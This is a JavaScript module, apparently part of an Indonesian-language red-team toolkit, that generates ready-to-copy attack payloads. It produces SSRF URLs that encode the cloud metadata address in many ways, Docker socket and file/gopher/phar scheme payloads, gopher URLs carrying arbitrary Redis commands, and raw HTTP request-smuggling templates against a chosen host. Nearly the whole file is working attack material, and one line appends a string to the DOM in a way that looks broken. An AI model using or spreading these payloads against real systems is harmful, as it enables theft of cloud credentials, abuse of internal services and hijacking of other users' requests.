import { h as T } from '../../core.js';

export const meta = {
  id: 'ssrf-forge',
  name: 'SSRF & Smuggling',
  cat: 'keamanan',
  icon: '🕳️',
  desc: 'Rakit payload SSRF (encoding IP, protokol) dan request smuggling mentah.',
  keywords: 'ssrf,smuggling,request,cl.te,te.cl,bypass,metadata,redteam,payload',
  since: '6.23.0',
};

const IP = [
  ['Desimal', 'http://2852039166/', '169.254.169.254 dalam satu angka'],
  ['Heksa bertitik', 'http://0xa9.0xfe.0xa9.0xfe/', 'Tiap oktet heksa'],
  ['Heksa utuh', 'http://0xA9FEA9FE/', 'Satu angka heksa'],
  ['Oktal', 'http://0251.0376.0251.0376/', 'Tiap oktet oktal'],
  ['Oktal pendek', 'http://0251.251.251.376/', 'Campur oktal/desimal'],
  ['IPv6-mapped', 'http://[::ffff:169.254.169.254]/', 'Bypass filter IPv4'],
  ['IPv6 expanded', 'http://[::ffff:a9fe:a9fe]/', 'Tanpa titik sama sekali'],
  ['Tanpa titik', 'http://169.254.169.254.nip.io/', 'DNS rebinding wildcard'],
  ['Userinfo trick', 'http://expected.com@169.254.169.254/', 'Parser yang salah baca bagian setelah @'],
  ['Backslash', 'http://expected.com\\@169.254.169.254/', 'Normalisasi berbeda antar server'],
  ['Redirect', 'https://tinyurl-milikmu/ke-metadata', 'Server mengikuti redirect ke internal'],
  ['Unix socket', 'http://unix:/var/run/docker.sock:/containers/json', 'Kalau klien HTTP mendukung socket'],
];

const PROTO = [
  ['file://', 'Baca berkas lokal'],
  ['gopher://', 'Kirim byte mentah ke layanan internal (redis/memcached)'],
  ['dict://', 'Protokol kamus, sering dipakai SSRF klasik'],
  ['ftp://', 'Kadang lolos filter http'],
  ['ldap://', 'Query direktori internal'],
  ['jar://', 'Java: baca arsip'],
  ['netdoc://', 'Java: baca berkas'],
  ['phar://', 'PHP: deserialisasi arsip'],
];

const SMUGGLE = [
  ['CL.TE (frontend pakai CL)', 'POST / HTTP/1.1\r\nHost: TARGET\r\nContent-Length: 13\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nSMUGGLED', 'Frontend baca Content-Length 13, backend baca chunked → sisa byte jadi request kedua'],
  ['TE.CL (frontend pakai TE)', 'POST / HTTP/1.1\r\nHost: TARGET\r\nContent-Length: 3\r\nTransfer-Encoding: chunked\r\n\r\n8\r\nSMUGGLED\r\n0\r\n\r\n', 'Frontend baca chunked, backend Content-Length 3'],
  ['TE.TE obfuscation', 'POST / HTTP/1.1\r\nHost: TARGET\r\nTransfer-Encoding: chunked\r\nTransfer-Encoding: xchunked\r\n\r\n0\r\n\r\n', 'Dua header TE; satu server mengabaikan yang tidak dikenal'],
  ['TE spasi', 'POST / HTTP/1.1\r\nHost: TARGET\r\nTransfer-Encoding : chunked\r\nContent-Length: 6\r\n\r\n0\r\n\r\nX', 'Spasi sebelum titik dua'],
  ['Header baru (tab)', 'POST / HTTP/1.1\r\nHost: TARGET\r\nTransfer-Encoding:\tchunked\r\nContent-Length: 6\r\n\r\n0\r\n\r\nX', 'Tab setelah titik dua'],
];

export function render(root) {
  const inTarget = T.input('text', 'host tujuan uji (untuk template smuggling)');
  const inRedis = T.input('text', 'perintah redis (opsional)', 'PING');
  const box = T.out();

  function kartu(judul, isi) {
    return '<div style="border:1px solid var(--line);border-radius:10px;padding:9px 11px;margin-bottom:9px">'
      + '<div style="font-size:12.5px;font-weight:700">' + T.esc(judul) + '</div>'
      + '<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11.5px;margin:6px 0">' + T.esc(isi) + '</pre></div>';
  }

  function ssrf() {
    T.show(box, '');
    const wrap = T.el('<div></div>');
    wrap.innerHTML = '<div style="font-weight:700;font-size:13.5px;margin-bottom:8px">Encoding alamat</div>'
      + IP.map(([n, p, k]) => kartu(n + ' — ' + k, p)).join('')
      + '<div style="font-weight:700;font-size:13.5px;margin:14px 0 8px">Protokol</div>'
      + PROTO.map(([p, k]) => kartu(p + ' — ' + k, p + 'TARGET')).join('');
    box.appendChild(wrap);
    box.appendChild(T.row(
      T.copyBtn(() => IP.map(([, p]) => p).join('\n'), 'Salin semua IP'),
      T.copyBtn(() => PROTO.map(([p]) => p).join('\n'), 'Salin protokol'),
    ));

    const redis = inRedis.value.trim() || 'PING';
    const gopher = 'gopher://127.0.0.1:6379/_' + encodeURIComponent(
      '*1\r\n$' + redis.length + '\r\n' + redis + '\r\n').replace(/%0D%0A/g, '%0D%0A');
    box.appendChild(T.el('<div style="font-weight:700;font-size:13.5px;margin:14px 0 8px">Gopher → Redis (baca dari payload)</div>'));
    box.appendChild(T.el('<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11.5px">' + T.esc(gopher) + '</pre>'));
    box.appendChild(T.row(T.copyBtn(() => gopher, 'Salin gopher')));
    box.appendChild(T.el('<p class="hint" style="margin-top:8px;line-height:1.6">Payload gopher hanya menghantar perintah RESP yang kamu tulis. Banyak klien HTTP modern sudah memblokir gopher — kalau ditolak, itu bukan bug payload-nya.</p>'));
  }

  function smuggling() {
    const target = inTarget.value.trim() || 'TARGET';
    T.show(box, '');
    box.appendChild(T.el('<div style="font-weight:700;font-size:13.5px;margin-bottom:8px">Request smuggling — kirim apa adanya</div>'));
    SMUGGLE.forEach(([nama, req, ket]) => {
      const isi = req.replace(/TARGET/g, target).replace(/\\r\\n/g, '\r\n');
      const blok = T.el('<div style="border:1px solid var(--line);border-radius:10px;padding:9px 11px;margin-bottom:9px"></div>');
      blok.innerHTML = '<div style="font-size:12.5px;font-weight:700">' + T.esc(nama) + '</div>'
        + '<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11px;margin:6px 0">' + T.esc(isi.replace(/\r\n/g, '⏎\n')) + '</pre>'
        + '<div class="hint" style="line-height:1.5">' + T.esc(ket) + '</div>';
      blok.appendChild(T.row(T.copyBtn(() => isi, 'Salin mentah')));
      box.appendChild(blok);
    });
    box.appendChild(T.el('<p class="hint" style="margin-top:6px;line-height:1.6">Kirim lewat klien yang tidak menormalkan header (mis. <code>nc</code> atau script Python dengan socket mentah). Browser dan curl akan merapikan header dan merusak uji ini.</p>'));
  }

  root.appendChild(T.label ? '' : '');
  root.appendChild(T.field('Host target (template)', inTarget, 'Dipakai mengganti TARGET di template. Tetap host yang kamu punya izin uji.'));
  root.appendChild(T.btn('SSRF payload', ssrf, true));
  root.appendChild(T.field('Perintah redis', inRedis, 'Untuk payload gopher. Default PING.'));
  root.appendChild(T.btn('Request smuggling', smuggling, true));
  root.appendChild(box);
}
